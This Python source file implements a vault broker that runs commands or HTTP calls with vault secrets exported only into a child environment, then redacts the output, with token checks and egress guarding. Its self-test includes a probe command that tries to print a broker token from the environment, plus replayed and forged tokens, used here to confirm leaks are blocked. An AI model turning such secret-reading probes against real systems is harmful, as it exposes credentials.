#!/usr/bin/env python3
"""Vault broker — the machine-side command wrapper (Phase 2).

WHAT THIS RUNS
  features/vault/vault-broker.py, synced to /data/home/qwenpaw/vault/
  on the machine. It runs a command with vault items exported into the
  child process environment, and scrubs the child's output before
  returning it. The value never enters the agent's process, context, or
  any log.

WHY A BROKER (and not just /vault/request)
  /vault/request covers HTTP calls the Worker can make itself. A CLI (gh,
  wrangler, a script that needs an API key in its environment) cannot go
  through the Worker — it needs the value in its own environment. The
  broker is the safe path for that: it fetches the value from the Worker
  over a mutually-authenticated channel, exports it as $VAR into the
  child, runs the command, and scrubs stdout/stderr with the redaction
  forms before returning. The broker keeps an in-memory redaction list
  for the whole process lifetime: every value it has ever handled stays
  redacted in every later output.

WHY TCP ON THE DOCKER BRIDGE (not a Unix socket, not 0.0.0.0)
  The caller is the QwenPaw agent, which runs INSIDE a Docker container.
  The container mounts only working/, working.secret/, working.backups/
  — a host Unix socket is not visible inside it, and adding a volume
  mount needs a container recreate (drops in-flight work). The container
  CAN reach the host via the Docker bridge gateway (172.18.0.1) — that is
  how it reaches the MCP proxy on 172.18.0.1:8898. So the broker binds
  to the bridge gateway (configurable via VAULT_BROKER_BIND, default
  172.18.0.1) on port 8896 (below the MCP proxy range 8897-8898; 8899 is the Aicontrol bridge), and requires the
  X-Vault-Broker-Token header on every call. It never binds 0.0.0.0: the
  InstaBox firewall blocks direct public access, but binding the bridge
  IP is the precise scope — only the container's network can reach it.

TOKEN
  VAULT_BROKER_TOKEN must be set in /data/home/qwenpaw/.env. It is the
  SAME value on both sides of the broker↔Worker channel (provisioned in
  one pass by scripts/provision-vault-master-secret.py): the broker
  presents it to the Worker's POST /vault/export, and callers present it
  to the broker. Without it the broker is CLOSED (fail closed) and
  /health says so. The agent reads its copy from
  /app/working.secret/vault-broker.token (written by the provisioning
  script at deploy time, mode 600) — inside the machine-trust boundary,
  which the vault does not remove (a skill that bypasses the broker can
  already read working.secret/ directly; the vault gives the SAFE path).

ENDPOINTS (all require X-Vault-Broker-Token, except /health and
  POST /sandbox/inject, which is token-gated instead)
  GET  /health          {ok, ready, reason} — ready is false without a token.
  POST /run             {names: [...], argv: [...], cwd?, timeoutSeconds?}
                        Runs argv with the named items exported as $VAR
                        (name `github-api` -> GITHUB_API). Returns
                        {ok, exitCode, stdout, stderr} with every handled
                        value redacted. A non-zero exit is reported, not
                        hidden — the command's own failure is its own.
  POST /request         {name, url, method?, body?, contentType?} — the
                        broker re-exports the value and makes the HTTP call
                        locally (it has no session cookie, so it cannot call
                        the Worker's session-gated /vault/request). The same
                        origin pin, policy, and redaction rules are enforced
                        here as in the Worker, and the redaction is applied
                        again on the way back (defence in depth).
  POST /sandbox/inject  {token, name, host?, job_id?, argv, cwd?,
                        timeoutSeconds?} — the sandbox half of T139. The
                        token is a short-lived scoped token minted with
                        SANDBOX_BROKER_KEY (see features/sandbox/
                        vault_tokens.py): audience `sandbox-inject`, exact
                        item + host scope, 90 s default / 300 s max TTL,
                        single-use jti. The broker verifies it (no broker
                        token is accepted here — the sandbox must never hold
                        one), fetches the named value from the Worker
                        /vault/export, runs argv with the value in the child
                        env ONLY, and scrubs the output. A refused token is
                        401; a missing/malformed SANDBOX_BROKER_KEY is 503
                        (fail closed). The token is consumed on first
                        successful verification even if the export or the
                        run then fails — single-use means single-use.

Install (Muse, machine side):
  install -d -m 0755 /data/home/qwenpaw/vault
  cp features/vault/vault-broker.py /data/home/qwenpaw/vault/
  cp features/vault/redact.py       /data/home/qwenpaw/vault/
  cp features/sandbox/vault_tokens.py /data/home/qwenpaw/vault/
  cp features/vault/qwenpaw-vault-broker.service /etc/systemd/system/
  systemctl daemon-reload && systemctl enable --now qwenpaw-vault-broker

  # verify (from the machine, as root):
  curl http://172.18.0.1:8896/health
"""

import json
import os
import re
import shlex
import subprocess
import sys
import threading
import urllib.parse
import urllib.request
import urllib.error
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from redact import redaction_forms, redact, StreamRedactor  # noqa: E402

WORKER_URL = os.environ.get("VAULT_WORKER_URL", "https://qwenpawx.pages.dev")
BIND = os.environ.get("VAULT_BROKER_BIND", "172.18.0.1")
PORT = int(os.environ.get("VAULT_BROKER_PORT", "8896"))
# Cloudflare (and some upstreams) block Python-urllib's default User-Agent
# with error 1010. The broker must identify itself explicitly on every
# outbound call, or _worker_export fails with a 403 and the whole broker
# reports upstream_error. Found live 2026-11-17: default UA -> 403/1010,
# curl UA -> 401 (the real vault gate).
USER_AGENT = "QwenPaw-Vault-Broker/1.0"
TOKEN = os.environ.get("VAULT_BROKER_TOKEN", "")
MAX_ARGV = 32
MAX_ARG_LEN = 4096
DEFAULT_TIMEOUT_S = 120
MAX_TIMEOUT_S = 600

# The in-memory redaction list for the whole process lifetime: every value
# the broker has ever handled stays redacted in every later output.
_redaction_forms = set()
_redaction_lock = threading.Lock()


def _add_forms(forms):
    with _redaction_lock:
        _redaction_forms.update(forms)


def _all_forms():
    with _redaction_lock:
        return sorted(_redaction_forms)


def _scrub(text):
    return redact(text, _all_forms())


def _env_file():
    return "/data/home/qwenpaw/.env"


def _worker_export(names):
    """Fetch values from the Worker. Returns {name: {kind, varName, value}}.
    The Worker verifies VAULT_BROKER_TOKEN constant-time."""
    if not TOKEN:
        raise RuntimeError("vault_broker_unconfigured")
    req = urllib.request.Request(
        WORKER_URL.rstrip("/") + "/vault/export",
        data=json.dumps({"names": names}).encode(),
        method="POST",
    )
    req.add_header("Content-Type", "application/json")
    req.add_header("X-Vault-Broker-Token", TOKEN)
    req.add_header("User-Agent", USER_AGENT)
    try:
        with urllib.request.build_opener().open(req, timeout=30) as resp:
            payload = json.loads(resp.read().decode())
    except urllib.error.HTTPError as e:
        try:
            payload = json.loads(e.read().decode())
        except Exception:
            payload = {"error": "upstream_error"}
        raise RuntimeError(payload.get("error", "upstream_error"))
    if "error" in payload:
        raise RuntimeError(payload.get("error", "upstream_error"))
    out = {}
    for item in payload.get("items", []):
        out[item["name"]] = item
        forms = redaction_forms(item["kind"], item["value"],
                                header_name=None, username=None)
        _add_forms(forms)
    return out


def _worker_list():
    """Fetch item metadata from the Worker. Returns the items list.
    The Worker verifies VAULT_BROKER_TOKEN constant-time. Metadata only:
    never a value, never a ciphertext, never a row id."""
    if not TOKEN:
        raise RuntimeError("vault_broker_unconfigured")
    req = urllib.request.Request(
        WORKER_URL.rstrip("/") + "/vault/list-broker",
        data=json.dumps({}).encode(),
        method="POST",
    )
    req.add_header("Content-Type", "application/json")
    req.add_header("X-Vault-Broker-Token", TOKEN)
    req.add_header("User-Agent", USER_AGENT)
    try:
        with urllib.request.build_opener().open(req, timeout=30) as resp:
            payload = json.loads(resp.read().decode())
    except urllib.error.HTTPError as e:
        try:
            payload = json.loads(e.read().decode())
        except Exception:
            payload = {"error": "upstream_error"}
        raise RuntimeError(payload.get("error", "upstream_error"))
    if "error" in payload:
        raise RuntimeError(payload.get("error", "upstream_error"))
    return payload.get("items", [])


# ---------------------------------------------------------------------------
# Sandbox inject (T139): the short-lived scoped token API.
#
# The broker mints nothing here — the runner mints (vault_tokens.
# mint_token, key from SANDBOX_BROKER_KEY) and the sandbox job carries
# the token. This side only VERIFIES, once, then fetches the named
# value and runs the child. The token is the ONLY credential the
# sandbox path accepts: the broker token (VAULT_BROKER_TOKEN) is never
# accepted on /sandbox/inject, so a leaked sandbox token cannot be
# replayed as a broker call — and the sandbox never holds the broker
# token in the first place.
# ---------------------------------------------------------------------------

_vault_tokens = None
_vault_tokens_tried = False
_SANDBOX_TOKEN_STORE = None
_egress_guard = None
_egress_guard_tried = False


def _load_egress_guard():
    """Import egress_guard.py (T123): same dir (machine layout, /data/home/
    qwenpaw/vault/egress_guard.py) or the repo layout (features/egress-guard/
    egress_guard.py). Returns the module or None if absent."""
    global _egress_guard, _egress_guard_tried
    if _egress_guard_tried:
        return _egress_guard
    _egress_guard_tried = True
    try:
        import egress_guard as _eg  # noqa: F401

        _egress_guard = _eg
        return _egress_guard
    except ImportError:
        pass
    try:
        import importlib.util

        candidate = os.path.join(
            os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
            "egress-guard", "egress_guard.py",
        )
        spec = importlib.util.spec_from_file_location("egress_guard", candidate)
        if spec is not None and spec.loader is not None:
            module = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(module)
            _egress_guard = module
    except Exception:
        _egress_guard = None
    return _egress_guard


def _load_vault_tokens():
    """Import vault_tokens.py: same dir (machine layout, /data/home/
    qwenpaw/vault/vault_tokens.py) or the repo layout (features/sandbox/
    vault_tokens.py, one dir up from features/vault/). Returns the
    module or None. Never raises for a missing file — the endpoint
    fails closed (503) when the module is absent."""
    global _vault_tokens, _vault_tokens_tried
    if _vault_tokens_tried:
        return _vault_tokens
    _vault_tokens_tried = True
    try:
        import vault_tokens as _vt  # noqa: F401

        _vault_tokens = _vt
        return _vault_tokens
    except ImportError:
        pass
    try:
        import importlib.util

        candidate = os.path.join(
            os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
            "sandbox", "vault_tokens.py",
        )
        spec = importlib.util.spec_from_file_location("vault_tokens", candidate)
        if spec is not None and spec.loader is not None:
            module = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(module)
            _vault_tokens = module
    except Exception:
        _vault_tokens = None
    return _vault_tokens


def _load_sandbox_keys():
    """Load the sandbox signing key(s) from the environment.

    SANDBOX_BROKER_KEY (32 random bytes, hex) is required; the optional
    SANDBOX_BROKER_KEY_PREVIOUS covers rotation (its kid verifies too).
    Keys are loaded per request so a rotation lands without a broker
    restart. Raises the token module's TokenError when the current key
    is missing or malformed — the endpoint answers 503, never 200.
    The key value is never printed or logged anywhere in this module.
    """
    vt = _load_vault_tokens()
    if vt is None:
        raise RuntimeError("vault_tokens module is not installed")
    keys = {}
    kid, key = vt.load_key()
    keys[kid] = key
    previous = os.environ.get("SANDBOX_BROKER_KEY_PREVIOUS", "").strip()
    if previous:
        try:
            pkid, pkey = vt.load_key({"SANDBOX_BROKER_KEY": previous})
        except Exception:
            pkid, pkey = None, None
        if pkid is not None and pkid != kid:
            keys[pkid] = pkey
    return keys


def _sandbox_token_store():
    """The single-use jti store for /sandbox/inject. In-memory, one per
    broker process: a restart forgets consumed ids, but every token
    also expires within 300 s, so the replay window after a restart is
    bounded by the TTL (see vault_tokens.TokenStore)."""
    global _SANDBOX_TOKEN_STORE
    vt = _load_vault_tokens()
    if vt is None:
        return None
    if _SANDBOX_TOKEN_STORE is None:
        _SANDBOX_TOKEN_STORE = vt.TokenStore()
    return _SANDBOX_TOKEN_STORE


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *args):
        # Never log request bodies or headers (they may name vault items,
        # and a log line is a leak surface). Log method + path only.
        sys.stderr.write("%s %s\n" % (self.command, self.path))

    def _send(self, status, payload):
        body = json.dumps(payload).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _read_json(self):
        length = int(self.headers.get("Content-Length") or 0)
        if length <= 0 or length > 1024 * 1024:
            return None
        try:
            return json.loads(self.rfile.read(length).decode())
        except Exception:
            return None

    def _require_token(self):
        if not TOKEN:
            return False
        supplied = self.headers.get("X-Vault-Broker-Token") or ""
        # Constant-time compare.
        if len(supplied) != len(TOKEN):
            return False
        diff = 0
        for a, b in zip(supplied, TOKEN):
            diff |= ord(a) ^ ord(b)
        return diff == 0

    def do_GET(self):  # noqa: N802
        if self.path == "/health":
            self._send(200, {
                "ok": True,
                "ready": bool(TOKEN),
                "reason": None if TOKEN else "VAULT_BROKER_TOKEN is not set",
            })
            return
        if self.path == "/list":
            # The agent's way to discover key names. Metadata only, never
            # a value — the Worker route behind it returns metadata only.
            if not self._require_token():
                self._send(401, {"error": "auth_required"})
                return
            try:
                items = _worker_list()
            except RuntimeError as e:
                self._send(502, {"error": "upstream_error", "detail": str(e)})
                return
            self._send(200, {"items": items})
            return
        if self.path == "/sandbox/inject":
            self._send(405, {"error": "method_not_allowed"})
            return
        self._send(404, {"error": "not_found"})

    def do_POST(self):  # noqa: N802
        if self.path == "/health":
            self._send(405, {"error": "method_not_allowed"})
            return
        # /sandbox/inject is token-gated, NOT broker-token-gated: the
        # sandbox must never hold VAULT_BROKER_TOKEN, so the broker
        # token is not accepted here at all. The scoped token in the
        # body is the only credential this endpoint honours.
        if self.path == "/sandbox/inject":
            body = self._read_json()
            if body is None:
                self._send(400, {"error": "bad_json"})
                return
            self._handle_sandbox_inject(body)
            return
        if not self._require_token():
            self._send(401, {"error": "auth_required"})
            return
        body = self._read_json()
        if body is None:
            self._send(400, {"error": "bad_json"})
            return
        if self.path == "/run":
            self._handle_run(body)
        elif self.path == "/request":
            self._handle_request(body)
        else:
            self._send(404, {"error": "not_found"})

    def _handle_run(self, body):
        names = body.get("names")
        argv = body.get("argv")
        if not isinstance(names, list) or not names or len(names) > 20:
            self._send(400, {"error": "bad_names"})
            return
        if not isinstance(argv, list) or not argv or len(argv) > MAX_ARGV:
            self._send(400, {"error": "bad_argv"})
            return
        for a in argv:
            if not isinstance(a, str) or not a or len(a) > MAX_ARG_LEN:
                self._send(400, {"error": "bad_argv"})
                return
        if any(not re.match(r"^[a-z][a-z0-9_-]{0,63}$", n) for n in names):
            self._send(400, {"error": "bad_name"})
            return
        timeout_s = body.get("timeoutSeconds", DEFAULT_TIMEOUT_S)
        try:
            timeout_s = int(timeout_s)
        except (TypeError, ValueError):
            self._send(400, {"error": "bad_timeout"})
            return
        timeout_s = max(1, min(timeout_s, MAX_TIMEOUT_S))
        cwd = body.get("cwd")
        if cwd is not None and not isinstance(cwd, str):
            self._send(400, {"error": "bad_cwd"})
            return
        try:
            items = _worker_export(names)
        except RuntimeError as e:
            self._send(502, {"error": str(e)})
            return
        eg = _load_egress_guard()
        if eg is not None:
            secrets_tuple = tuple(it["value"] for it in items.values() if it.get("value"))
            extra = tuple(
                h for it in items.values()
                for h in [urllib.parse.urlparse(it.get("origin") or "").hostname]
                if h
            )
            cmd_str = " ".join(shlex.quote(a) for a in argv)
            dec = eg.check_shell_command(
                cmd_str,
                allowlist=eg.load_allowlist(extra_hosts=extra),
                known_secrets=secrets_tuple,
            )
            if not dec.allowed:
                self._send(403, {"error": "egress_denied", "rule": dec.rule,
                                 "reason": eg.redact_text(dec.reason, secrets_tuple)})
                return
        # Build the child env: the named items exported as $VAR, on top of
        # a minimal inherited env. The value never enters this process's
        # own os.environ — only the child's.
        child_env = {
            "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
            "HOME": os.environ.get("HOME", "/root"),
        }
        for n, item in items.items():
            child_env[item["varName"]] = item["value"]
        try:
            proc = subprocess.run(
                argv, env=child_env, cwd=cwd, timeout=timeout_s,
                capture_output=True, text=True, errors="replace",
            )
            # Scrub the output with EVERY form this broker has ever handled
            # (not just this run's) — a value from an earlier run must stay
            # hidden in a later run's output too.
            self._send(200, {
                "ok": True,
                "exitCode": proc.returncode,
                "stdout": _scrub(proc.stdout or ""),
                "stderr": _scrub(proc.stderr or ""),
            })
        except subprocess.TimeoutExpired as e:
            self._send(200, {
                "ok": True,
                "exitCode": None,
                "stdout": _scrub((e.stdout or b"").decode("utf-8", "replace") if isinstance(e.stdout, bytes) else (e.stdout or "")),
                "stderr": _scrub((e.stderr or b"").decode("utf-8", "replace") if isinstance(e.stderr, bytes) else (e.stderr or "")),
                "timedOut": True,
            })
        except Exception as e:
            self._send(500, {"error": "run_failed", "detail": str(e)[:200]})

    def _handle_sandbox_inject(self, body):
        """POST /sandbox/inject (T139): run argv with ONE vault value in
        the child env, gated by a short-lived scoped token — not by the
        broker token.

        Order matters and is deliberate: (1) validate the shape,
        (2) verify the token (exact item + host scope, audience
        `sandbox-inject`, TTL, single-use jti) — a refused token never
        reaches the Worker, (3) fetch the named value from the Worker
        /vault/export, (4) run argv with the value in the child env
        ONLY, (5) scrub the output with every redaction form this
        broker has ever handled. The token is consumed by step (2)
        even if (3) or (4) then fails: single-use means the token is
        spent on first presentation, not on first success. The token
        string itself is never logged (log_message records method +
        path only) and never echoed back in an error.
        """
        token = body.get("token")
        if not isinstance(token, str) or not token:
            self._send(400, {"error": "bad_token"})
            return
        name = body.get("name")
        if not isinstance(name, str) or not re.match(r"^[a-z][a-z0-9_-]{0,63}$", name):
            self._send(400, {"error": "bad_name"})
            return
        job_id = body.get("job_id")
        if job_id is not None and not isinstance(job_id, str):
            self._send(400, {"error": "bad_job_id"})
            return
        host = body.get("host")
        if host is not None:
            if not isinstance(host, str) or not host:
                self._send(400, {"error": "bad_host"})
                return
            host = host.lower()
        argv = body.get("argv")
        if not isinstance(argv, list) or not argv or len(argv) > MAX_ARGV:
            self._send(400, {"error": "bad_argv"})
            return
        for a in argv:
            if not isinstance(a, str) or not a or len(a) > MAX_ARG_LEN:
                self._send(400, {"error": "bad_argv"})
                return
        timeout_s = body.get("timeoutSeconds", DEFAULT_TIMEOUT_S)
        try:
            timeout_s = int(timeout_s)
        except (TypeError, ValueError):
            self._send(400, {"error": "bad_timeout"})
            return
        timeout_s = max(1, min(timeout_s, MAX_TIMEOUT_S))
        cwd = body.get("cwd")
        if cwd is not None and not isinstance(cwd, str):
            self._send(400, {"error": "bad_cwd"})
            return
        vt = _load_vault_tokens()
        if vt is None:
            self._send(503, {"error": "sandbox_unconfigured",
                             "detail": "vault_tokens module is not installed"})
            return
        try:
            keys = _load_sandbox_keys()
        except RuntimeError:
            self._send(503, {"error": "sandbox_unconfigured",
                             "detail": "vault_tokens module is not installed"})
            return
        except Exception:
            # load_key raises TokenError when SANDBOX_BROKER_KEY is
            # missing or malformed. Fail closed, and say only that the
            # key is the problem — never anything about the key itself.
            self._send(503, {"error": "sandbox_unconfigured",
                             "detail": "SANDBOX_BROKER_KEY is not set or malformed"})
            return
        store = _sandbox_token_store()
        try:
            vt.verify_token(token, keys, required_item=name,
                            required_host=host, job_id=job_id or None,
                            store=store)
        except Exception as exc:
            # TokenError messages are generic reasons (bad signature,
            # expired, out of scope, already used) — safe to return.
            self._send(401, {"error": "sandbox_token_refused",
                             "detail": str(exc)[:120]})
            return
        try:
            items = _worker_export([name])
        except RuntimeError as e:
            self._send(502, {"error": str(e)})
            return
        if name not in items:
            self._send(502, {"error": "upstream_error"})
            return
        item = items[name]
        eg = _load_egress_guard()
        if eg is not None:
            extra = tuple(h for h in [host, urllib.parse.urlparse(item.get("origin") or "").hostname] if h)
            cmd_str = " ".join(shlex.quote(a) for a in argv)
            dec = eg.check_shell_command(
                cmd_str,
                allowlist=eg.load_allowlist(extra_hosts=extra),
                known_secrets=(item["value"],),
            )
            if not dec.allowed:
                self._send(403, {"error": "egress_denied", "rule": dec.rule,
                                 "reason": eg.redact_text(dec.reason, (item["value"],))})
                return
        # Same minimal child env as /run: the named item exported as
        # $VAR, on top of PATH/HOME only. The value never enters this
        # process's own os.environ — only the child's.
        child_env = {
            "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
            "HOME": os.environ.get("HOME", "/root"),
        }
        child_env[item["varName"]] = item["value"]
        try:
            proc = subprocess.run(
                argv, env=child_env, cwd=cwd, timeout=timeout_s,
                capture_output=True, text=True, errors="replace",
            )
            self._send(200, {
                "ok": True,
                "exitCode": proc.returncode,
                "stdout": _scrub(proc.stdout or ""),
                "stderr": _scrub(proc.stderr or ""),
            })
        except subprocess.TimeoutExpired as e:
            self._send(200, {
                "ok": True,
                "exitCode": None,
                "stdout": _scrub((e.stdout or b"").decode("utf-8", "replace") if isinstance(e.stdout, bytes) else (e.stdout or "")),
                "stderr": _scrub((e.stderr or b"").decode("utf-8", "replace") if isinstance(e.stderr, bytes) else (e.stderr or "")),
                "timedOut": True,
            })
        except Exception as e:
            self._send(500, {"error": "run_failed", "detail": str(e)[:200]})

    def _handle_request(self, body):
        # Defence in depth: the broker re-exports the value and makes the
        # HTTP call locally (it has no session cookie, so it cannot call
        # the Worker's session-gated /vault/request). The same origin pin,
        # policy, and redaction rules are enforced here as in the Worker.
        name = body.get("name")
        url = body.get("url")
        method = (body.get("method") or "GET").upper()
        req_body = body.get("body")
        content_type = body.get("contentType")
        if not isinstance(name, str) or not re.match(r"^[a-z][a-z0-9_-]{0,63}$", name):
            self._send(400, {"error": "bad_name"})
            return
        if not isinstance(url, str) or not url:
            self._send(400, {"error": "bad_url"})
            return
        if method not in ("GET", "POST", "PUT", "PATCH", "DELETE", "HEAD"):
            self._send(400, {"error": "bad_method"})
            return
        try:
            items = _worker_export([name])
        except RuntimeError as e:
            self._send(502, {"error": str(e)})
            return
        item = items[name]
        # Origin pin, enforced here exactly as the Worker enforces it in
        # /vault/request: the requested URL must be on the item's pinned
        # origin, with no userinfo or hash. The pin comes from the Worker's
        # export response (metadata, not a value).
        import urllib.parse
        try:
            target = urllib.parse.urlparse(url)
        except Exception:
            self._send(400, {"error": "bad_url"})
            return
        if target.scheme != "https" or target.username or target.password or target.fragment:
            self._send(400, {"error": "bad_url"})
            return
        origin = item.get("origin") or ""
        if item["kind"] == "command":
            self._send(400, {"error": "vault_command_not_requestable"})
            return
        if not origin or (target.scheme + "://" + target.netloc) != origin:
            self._send(403, {"error": "vault_origin_mismatch"})
            return
        value = item["value"]
        eg = _load_egress_guard()
        if eg is not None:
            extra = tuple(h for h in [target.hostname] if h)
            req_headers = {"Content-Type": content_type} if content_type else None
            dec = eg.check_request(
                url, method=method, headers=req_headers, body=req_body,
                allowlist=eg.load_allowlist(extra_hosts=extra),
                known_secrets=(value,),
            )
            if not dec.allowed:
                self._send(403, {"error": "egress_denied", "rule": dec.rule,
                                 "reason": eg.redact_text(dec.reason, (value,))})
                return
        headers = {}
        if item["kind"] == "bearer":
            headers["Authorization"] = "Bearer " + value
        elif item["kind"] == "basic":
            headers["Authorization"] = "Basic " + value
        elif item["kind"] == "header":
            header_name = item.get("headerName")
            if not header_name:
                self._send(400, {"error": "bad_header_name"})
                return
            headers[header_name] = value
        if content_type:
            headers["Content-Type"] = content_type
        headers["Accept"] = "application/json, */*;q=0.8"
        headers["User-Agent"] = USER_AGENT
        try:
            req = urllib.request.Request(url, data=req_body.encode() if req_body else None,
                                         headers=headers, method=method)
            with urllib.request.build_opener().open(req, timeout=30) as resp:
                raw = resp.read(1024 * 1024 + 1)
                status = resp.status
        except urllib.error.HTTPError as e:
            raw = e.read(1024 * 1024 + 1) if e.fp else b""
            status = e.code
        except Exception:
            self._send(502, {"error": "upstream_error"})
            return
        text = raw[:1024 * 1024].decode("utf-8", "replace")
        truncated = len(raw) > 1024 * 1024 or len(text) > 20000
        forms = redaction_forms(item["kind"], value,
                                header_name=item.get("headerName"), username=None)
        _add_forms(forms)
        redacted = redact(text, forms)
        out_body = redacted[:20000] if len(redacted) > 20000 else redacted
        self._send(200, {"status": status, "body": out_body, "truncated": truncated})


def _selftest():
    """Machine-free checks for redact.py + the broker's validation."""
    from redact import redaction_forms as rf, redact as rd, StreamRedactor
    checks = []

    def check(name, cond, detail=""):
        checks.append((name, bool(cond)))
        if not cond and detail:
            print(f"  FAIL detail {name}: {detail}")

    # Bearer forms: raw, scheme variants, JSON-escaped, percent-encoded.
    f = rf("bearer", "ghp_abc123XYZ")
    check("bearer raw present", "ghp_abc123XYZ" in f)
    check("bearer scheme present", "Bearer ghp_abc123XYZ" in f)
    check("bearer json-escaped present", "ghp_abc123XYZ" in f)
    # A short raw value is never itself a form (minimum length 8) — the
    # scheme-prefixed forms ("Bearer abc") are long enough and are present.
    short_forms = rf("bearer", "abc")
    check("short raw value is NOT a redaction form", "abc" not in short_forms)
    check("short value still gets scheme forms", "Bearer abc" in short_forms)
    # Redaction merges overlapping forms into one marker.
    text = "Authorization: Bearer ghp_abc123XYZ and again ghp_abc123XYZ"
    out = rd(text, f)
    check("redact replaces all", "ghp_abc123XYZ" not in out and out.count("[redacted]") == 2)
    # Basic: decoded user:pass + password alone.
    import base64 as _b64
    b64 = _b64.b64encode(b"user:s3cretpass").decode()
    fb = rf("basic", b64, username="user")
    check("basic decoded present", "user:s3cretpass" in fb)
    check("basic password present", "s3cretpass" in fb)
    check("basic b64 present", b64 in fb)
    # Streaming redactor: a value split across chunks is still hidden.
    sr = StreamRedactor(f)
    part1 = sr.push("prefix Bearer ghp_abc")
    part2 = sr.push("123XYZ suffix")
    tail = sr.flush()
    joined = part1 + part2 + tail
    check("stream split value hidden", "ghp_abc123XYZ" not in joined and "[redacted]" in joined)
    # Cloudflare blocks Python-urllib's default UA with 1010 (found live
    # 2026-11-17); the broker must send its own User-Agent on every call.
    check("broker sends its own User-Agent", bool(USER_AGENT) and "urllib" not in USER_AGENT.lower())
    check("broker User-Agent is not the Python default", USER_AGENT != "Python-urllib/3.13")
    # The broker's own validation: bad names rejected by the regex.
    check("bad name rejected", not re.match(r"^[a-z][a-z0-9_-]{0,63}$", "Bad Name"))
    check("good name accepted", bool(re.match(r"^[a-z][a-z0-9_-]{0,63}$", "github-api")))
    # The broker's GET /list endpoint (the agent's way to discover key
    # names): served live on an ephemeral port with a test token and a
    # stubbed _worker_list, so no Worker or D1 is needed here.
    import threading as _threading
    import urllib.request as _urlreq
    global TOKEN, _worker_list, _worker_export
    _old_token = TOKEN
    _old_worker_list = _worker_list
    TOKEN = "test-broker-token-0123456789"

    def _fake_list():
        return [{"name": "github-api", "kind": "bearer",
                 "origin": "https://api.github.com", "title": "GitHub personal access token",
                 "policy": "allow", "scope": "agent"}]
    _worker_list = _fake_list
    _srv = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    _port = _srv.server_address[1]
    _th = _threading.Thread(target=_srv.serve_forever, daemon=True)
    _th.start()
    try:
        def _get(path, token=None):
            req = _urlreq.Request(f"http://127.0.0.1:{_port}{path}", method="GET")
            if token:
                req.add_header("X-Vault-Broker-Token", token)
            try:
                with _urlreq.build_opener().open(req, timeout=5) as resp:
                    return resp.status, json.loads(resp.read().decode())
            except _urlreq.HTTPError as e:
                try:
                    return e.code, json.loads(e.read().decode())
                except Exception:
                    return e.code, {}
        s, _ = _get("/list")
        check("broker /list without token -> 401", s == 401)
        s, _ = _get("/list", "wrong-token")
        check("broker /list with wrong token -> 401", s == 401)
        s, payload = _get("/list", "test-broker-token-0123456789")
        check("broker /list with token -> 200", s == 200)
        check("broker /list returns metadata only",
              isinstance(payload.get("items"), list)
              and payload["items"] and payload["items"][0].get("name") == "github-api"
              and "value" not in payload["items"][0]
              and "ciphertext" not in payload["items"][0])
        s, _ = _get("/health")
        check("broker /health still 200 with /list present", s == 200)
        # POST /sandbox/inject (T139): served live on the same ephemeral
        # port, with a stubbed _worker_export and a test SANDBOX key, so
        # no Worker or D1 is needed here. The fake value is built by
        # concatenation (never a literal secret-shaped string).
        vt = _load_vault_tokens()
        check("sandbox inject selftest: vault_tokens loads", vt is not None)
        if vt is not None:
            def _post(path, payload, broker_token=None):
                req = _urlreq.Request(f"http://127.0.0.1:{_port}{path}",
                                      data=json.dumps(payload).encode(), method="POST")
                req.add_header("Content-Type", "application/json")
                if broker_token:
                    req.add_header("X-Vault-Broker-Token", broker_token)
                try:
                    with _urlreq.build_opener().open(req, timeout=5) as resp:
                        return resp.status, json.loads(resp.read().decode())
                except _urlreq.HTTPError as e:
                    try:
                        return e.code, json.loads(e.read().decode())
                    except Exception:
                        return e.code, {}

            _fake_value = "ghp_" + "K" * 30  # fake, never a real key
            _fake_key_hex = "33" * 32  # fake test signing key, never real

            def _fake_export(names):
                out = {}
                for n in names:
                    if n == "github-api":
                        item = {"name": n, "kind": "bearer",
                                "varName": "GITHUB_API", "value": _fake_value}
                        out[n] = item
                        _add_forms(redaction_forms(item["kind"], item["value"],
                                                   header_name=None, username=None))
                return out

            _old_worker_export = _worker_export
            _worker_export = _fake_export
            _old_sandbox_key = os.environ.get("SANDBOX_BROKER_KEY")
            os.environ["SANDBOX_BROKER_KEY"] = _fake_key_hex
            try:
                _kid, _key = vt.load_key({"SANDBOX_BROKER_KEY": _fake_key_hex})

                def _mint(items, hosts, job="job-001"):
                    return vt.mint_token(_key, _kid, job, items, hosts, ttl_s=90)

                _child = [sys.executable, "-c",
                          "import os,sys; sys.stdout.write(os.environ.get('GITHUB_API',''))"]
                _env_probe = [sys.executable, "-c",
                              "import os,sys; sys.stdout.write(os.environ.get('VAULT_BROKER_TOKEN','ABSENT'))"]
                _tok1 = _mint(["github-api"], ["api.github.com"])
                s, payload = _post("/sandbox/inject",
                                   {"token": _tok1, "name": "github-api",
                                    "host": "api.github.com", "job_id": "job-001",
                                    "argv": _child})
                check("sandbox inject with a valid token -> 200, value scrubbed",
                      s == 200 and payload.get("exitCode") == 0
                      and payload.get("stdout") == "[redacted]"
                      and _fake_value not in json.dumps(payload))
                _tok2 = _mint(["github-api"], ["api.github.com"])
                s, payload = _post("/sandbox/inject",
                                   {"token": _tok2, "name": "github-api",
                                    "argv": _env_probe})
                check("sandbox inject child env has no broker token",
                      s == 200 and payload.get("stdout") == "ABSENT")
                s, payload = _post("/sandbox/inject",
                                   {"token": _tok1, "name": "github-api",
                                    "argv": _child})
                check("sandbox inject replay of a used token -> 401", s == 401,
                      f"status={s}")
                s, payload = _post("/sandbox/inject",
                                   {"token": "v1.bad.bad", "name": "github-api",
                                    "argv": _child})
                check("sandbox inject with a bad token -> 401", s == 401,
                      f"status={s}")
                s, payload = _post("/sandbox/inject",
                                   {"name": "github-api", "argv": _child},
                                   broker_token="test-broker-token-0123456789")
                check("sandbox inject: broker token alone grants nothing (400, no token)",
                      s == 400 and payload.get("error") == "bad_token")
                _tok_wrong = _mint(["cloudflare-api"], ["api.cloudflare.com"])
                s, payload = _post("/sandbox/inject",
